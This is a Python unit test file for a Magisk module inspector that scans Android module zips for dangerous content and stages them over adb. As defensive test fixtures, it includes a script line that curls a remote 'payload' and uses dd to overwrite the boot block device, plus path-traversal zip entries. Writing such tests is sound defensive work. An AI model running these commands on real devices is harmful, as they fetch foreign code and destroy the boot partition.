import subprocess
import tempfile
import unittest
import zipfile
from pathlib import Path
from unittest.mock import Mock

from src.core.magisk_module_inspector import MagiskModuleInspector, MagiskModuleError


class MagiskModuleInspectorTests(unittest.TestCase):
    def make_module(self, folder, scripts=None, prop=None, name="module.zip"):
        path = Path(folder) / name
        with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as z:
            z.writestr("module.prop", prop or "id=test.module\nname=Test Module\nversion=1.0\nversionCode=1\nauthor=ACID\ndescription=Safe test\n")
            z.writestr("customize.sh", "#!/system/bin/sh\necho module\n")
            for key, value in (scripts or {}).items():
                z.writestr(key, value)
        return path

    def test_inspects_module_without_executing_script(self):
        with tempfile.TemporaryDirectory() as temp:
            path = self.make_module(temp)
            report = MagiskModuleInspector.inspect(path)
            self.assertEqual(report.module_id, "test.module")
            self.assertEqual(report.name, "Test Module")
            self.assertIn("customize.sh", report.scripts)
            self.assertEqual(len(report.sha256), 64)

    def test_warns_about_network_and_raw_partition_commands(self):
        with tempfile.TemporaryDirectory() as temp:
            path = self.make_module(temp, scripts={
                "service.sh": "curl https://example.invalid/payload; dd if=/sdcard/x of=/dev/block/by-name/boot\n"
            })
            report = MagiskModuleInspector.inspect(path)
            joined = " ".join(report.warnings)
            self.assertIn("síťové stahování", joined)
            self.assertIn("zápis surových blokových zařízení", joined)

    def test_requires_module_prop_at_zip_root(self):
        with tempfile.TemporaryDirectory() as temp:
            path = Path(temp) / "nested.zip"
            with zipfile.ZipFile(path, "w") as z:
                z.writestr("folder/module.prop", "id=test\n")
            with self.assertRaisesRegex(MagiskModuleError, "module.prop"):
                MagiskModuleInspector.inspect(path)

    def test_rejects_path_traversal(self):
        with tempfile.TemporaryDirectory() as temp:
            path = self.make_module(temp)
            with zipfile.ZipFile(path, "a") as z:
                z.writestr("../outside.txt", "bad")
            with self.assertRaisesRegex(MagiskModuleError, "Nebezpečná cesta"):
                MagiskModuleInspector.inspect(path)

    def test_rejects_bad_module_id(self):
        with tempfile.TemporaryDirectory() as temp:
            path = self.make_module(temp, prop="id=../../evil\nname=Bad\nversion=1\n")
            with self.assertRaisesRegex(MagiskModuleError, "platné ID"):
                MagiskModuleInspector.inspect(path)

    def test_rejects_non_zip(self):
        with tempfile.TemporaryDirectory() as temp:
            p = Path(temp) / "module.apk"
            p.write_bytes(b"PK")
            with self.assertRaises(MagiskModuleError):
                MagiskModuleInspector.inspect(p)

    def test_stage_to_device_runs_only_adb_mkdir_and_push(self):
        with tempfile.TemporaryDirectory() as temp:
            path = self.make_module(temp)
            runner = Mock(side_effect=[
                subprocess.CompletedProcess([], 0, "device\n", ""),
                subprocess.CompletedProcess([], 0, "", ""),
                subprocess.CompletedProcess([], 0, "1 file pushed\n", ""),
            ])
            remote = MagiskModuleInspector.stage_to_device("adb", "SER123", path, runner=runner)
            self.assertTrue(remote.startswith("/sdcard/Download/ACID-FLASH-Magisk/"))
            commands = [call.args[0] for call in runner.call_args_list]
            self.assertEqual(commands[0], ["adb", "-s", "SER123", "get-state"])
            self.assertIn("push", commands[-1])

    def test_stage_requires_authorized_device(self):
        with tempfile.TemporaryDirectory() as temp:
            path = self.make_module(temp)
            runner = Mock(return_value=subprocess.CompletedProcess([], 1, "unauthorized", ""))
            with self.assertRaisesRegex(MagiskModuleError, "autorizováno"):
                MagiskModuleInspector.stage_to_device("adb", "SER123", path, runner=runner)
            self.assertEqual(runner.call_count, 1)


if __name__ == "__main__":
    unittest.main()
